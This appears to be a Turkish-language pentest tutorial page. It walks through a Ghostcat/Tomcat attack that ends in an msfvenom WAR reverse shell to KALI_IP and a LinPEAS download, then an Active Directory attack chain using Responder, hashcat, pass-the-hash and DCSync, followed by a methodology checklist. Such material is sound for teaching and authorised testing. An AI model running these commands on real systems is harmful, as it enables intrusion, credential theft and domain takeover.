# 🏆 Gerçek Senaryo & Lab

> Uçtan uca pentest senaryoları: HackTheBox makine çözümü, şirket içi ağ testi ve tam pentest metodolojisi uygulaması.

---

## 🗺️ Pentest Metodolojisi

```text
1. Kapsam Belirleme    → Ne test edilecek? Sınırlar neler?
2. Bilgi Toplama       → Pasif + Aktif keşif
3. Zafiyet Tarama      → Açık tespiti
4. Exploitation        → Erişim sağlama
5. Post-Exploitation   → Lateral movement, data exfil
6. Raporlama          → Bulgular ve öneriler
```

---

## 🎯 Senaryo 1: Harici Web Sunucu Saldırısı

### Hedef

```text
Şirket: hedef.com
Kapsam: 93.184.216.34 (web sunucu)
Yetki: Yazılı pentest sözleşmesi
Süre: 5 gün
```

### Adım 1 — Bilgi Toplama

```bash
# WHOIS
whois hedef.com

# DNS keşfi
dig hedef.com ANY
dnsrecon -d hedef.com

# Subdomain keşfi
subfinder -d hedef.com -o subdomains.txt
cat subdomains.txt
# → dev.hedef.com (bu ilginç!)
# → staging.hedef.com
# → api.hedef.com

# Web teknoloji tespiti
whatweb https://hedef.com
whatweb https://dev.hedef.com
# → Apache 2.4.29, PHP 7.2, WordPress 5.8

# Shodan
shodan host 93.184.216.34
```

### Adım 2 — Port Tarama

```bash
sudo nmap -sS -sV -sC -p- --min-rate 5000 93.184.216.34 -oA tarama

# Sonuç:
# 22/tcp   open  ssh     OpenSSH 7.9
# 80/tcp   open  http    Apache httpd 2.4.29
# 443/tcp  open  https   Apache httpd 2.4.29
# 8080/tcp open  http    Apache Tomcat 9.0.31
```

### Adım 3 — Zafiyet Tespiti

```bash
# Web tarama
nikto -h https://hedef.com
nikto -h http://hedef.com:8080

# WordPress tarama
wpscan --url https://hedef.com --enumerate u,p,t
# Çıktı: admin kullanıcı bulundu, TimThumb plugin 2.8.12

# Tomcat 9.0.31 — searchsploit
searchsploit "apache tomcat 9.0"
# CVE-2020-1938 Ghostcat → AJP port 8009!

# AJP port kontrolü
nmap -p 8009 93.184.216.34
# 8009/tcp open ajp13 → AÇIK!
```

### Adım 4 — Exploitation

```bash
# Ghostcat (CVE-2020-1938) ile dosya okuma
python3 ghostcat.py -H 93.184.216.34 -p 8009 \
  -f /WEB-INF/web.xml
# Çıktı: Kullanıcı adı ve şifre leak!

# Elde edilen kimlik bilgisi ile Tomcat Manager girişi
curl -u tomcat:s3cr3t http://93.184.216.34:8080/manager/html

# WAR dosyası ile reverse shell
msfvenom -p java/shell_reverse_tcp LHOST=KALI_IP LPORT=4444 -f war -o shell.war
curl -u tomcat:s3cr3t http://hedef:8080/manager/text/deploy?path=/shell -T shell.war

# Dinleyici
nc -lvnp 4444

# Shell tetikle
curl http://hedef:8080/shell/
# Shell alındı: www-data@server
```

### Adım 5 — Privilege Escalation

```bash
# LinPEAS çalıştır
wget http://KALI_IP:8080/linpeas.sh -O /tmp/lpe.sh
chmod +x /tmp/lpe.sh && /tmp/lpe.sh 2>&1 | tee /tmp/lpe_out.txt

# Sonuç: sudo -l
# www-data ALL=(ALL) NOPASSWD: /usr/bin/find

# GTFOBins
sudo find . -exec /bin/bash \; -quit
# root@server:#
```

---

## 🎯 Senaryo 2: İç Ağ Penetrasyon Testi

### Başlangıç Noktası

```bash
# VPN veya fiziksel erişimle iç ağdasın
# IP: 192.168.1.50/24
# Görev: Etki alanı admin yetkisi al

# Ağ keşfi
sudo nmap -sn 192.168.1.0/24 -oG canlilar.txt
grep Up canlilar.txt | awk '{print $2}' > hedefler.txt

# Hızlı SMB tarama
crackmapexec smb 192.168.1.0/24
# Çıktı:
# 192.168.1.10 DC01 [*] Windows Server 2019 x64 SMB signing: True
# 192.168.1.20 WEB01 [*] Windows Server 2016 x64 SMB signing: False ← HEDEF
# 192.168.1.30 DEV01 [*] Windows 10 x64 SMB signing: False
```

### LLMNR Poisoning

```bash
# Responder çalıştır
sudo responder -I eth0 -w -d

# Birkaç dakika bekle...
# [SMB] NTLMv2 yakalandı:
# admin::DOMAIN:ab12cd34...:hash_buraya

# Hash kır
hashcat -m 5600 ntlmv2.txt /usr/share/wordlists/rockyou.txt
# admin:Parola123
```

### Lateral Movement

```bash
# Kimlik bilgisiyle ağ tarama
crackmapexec smb 192.168.1.0/24 -u admin -p 'Parola123'
# 192.168.1.20 WEB01 [+] DOMAIN\admin:Parola123 (Pwn3d!) ← LOCAL ADMIN!

# Oturum aç
evil-winrm -i 192.168.1.20 -u admin -p 'Parola123'
*Evil-WinRM* PS C:\Users\admin\Desktop>

# Hash dump
crackmapexec smb 192.168.1.20 -u admin -p 'Parola123' --sam
# svc_backup:1105:aad3b435b:5e3ab14a... ← Domain kullanıcısı hash

# Domain admin kontrol
crackmapexec smb 192.168.1.10 -u svc_backup -H '5e3ab14a...'
# DC01 [+] DOMAIN\svc_backup (Pwn3d!) ← DOMAIN ADMIN!
```

### DCSync ile Hash Dump

```bash
python3 impacket/secretsdump.py DOMAIN/svc_backup@192.168.1.10 -hashes :5e3ab14a...
# Administrator:500:aad3b435:e45a314c...

# Domain admin ile oturum
evil-winrm -i 192.168.1.10 -u administrator -H 'e45a314c...'
*Evil-WinRM* PS C:\Users\Administrator\Desktop> whoami
DOMAIN\administrator
```

---

## 🖥️ HackTheBox Çözüm Yaklaşımı

```bash
# 1. Makineye bağlan (OpenVPN)
sudo openvpn lab_kullanici.ovpn

# 2. Hedef: 10.10.10.X

# 3. Tam tarama
sudo nmap -sS -sV -sC -p- --min-rate 5000 10.10.10.X -oA htb_tarama

# 4. Servisleri incele
# Web varsa → Burp + gobuster + nikto
# SMB varsa → smbclient + crackmapexec
# SSH varsa → versiyon + default cred

# 5. Foothold (İlk erişim)
# → Web açığı ile shell
# → Brute-force ile SSH
# → Exploit ile RCE

# 6. User flag
cat /home/kullanici/user.txt

# 7. Privilege Escalation
./linpeas.sh → Zafiyet bul → Exploit

# 8. Root flag
cat /root/root.txt

# Metodoloji notu: Wasted time olmaması için
# Her servis için paralel araştırma yap
# Rabbit hole'a girme → Farklı açıdan bak
# Not tut! Her komutu ve çıktısını kaydet
```

---

## 📋 Pentest Kontrol Listesi

```diff
Keşif:
+ WHOIS + DNS + Subdomain ✓
+ Shodan / Censys ✓
+ theHarvester (email, çalışan) ✓
+ Google Dorking ✓

Tarama:
+ Nmap (-sV -sC -p-) ✓
+ Web (Nikto + Gobuster + Burp) ✓
+ Zafiyet tarama (searchsploit + Nmap vuln) ✓

Exploitation:
+ Açıktan yararlan ✓
+ Reverse shell / Meterpreter ✓
+ Hash / şifre topla ✓

Post-Exploitation:
+ Kullanıcı ve grup bilgisi ✓
+ Ağ bilgisi (pivot?) ✓
+ Kimlik bilgileri ✓
+ Privilege escalation ✓
+ Persistence (yetkili ise) ✓
+ Lateral movement ✓

Raporlama:
+ Zaman çizelgesi ✓
+ Ekran görüntüleri ✓
+ CVSS skorları ✓
+ Düzeltme önerileri ✓
```

---

## 🎯 Özet

```diff
+ Pentest metodoloji: Keşif → Tarama → Exploit → PrivEsc → Rapor
+ Ghostcat (CVE-2020-1938) Tomcat AJP açığı — hâlâ yaygın
+ LLMNR Poisoning + Responder iç ağda kimlik bilgisi için ilk tercih
+ SMB Signing False → SMB Relay saldırısı
+ LinPEAS sudo -l SUID cron gibi vektörleri otomatik bulur
+ evil-winrm WinRM açık Windows sistemlerde shell almayı kolaylaştırır
+ DCSync domain admin yetkisiyle tüm hash'leri çeker
+ Not tut! Komutları ve çıktıları kaydet — raporlama için şart
```
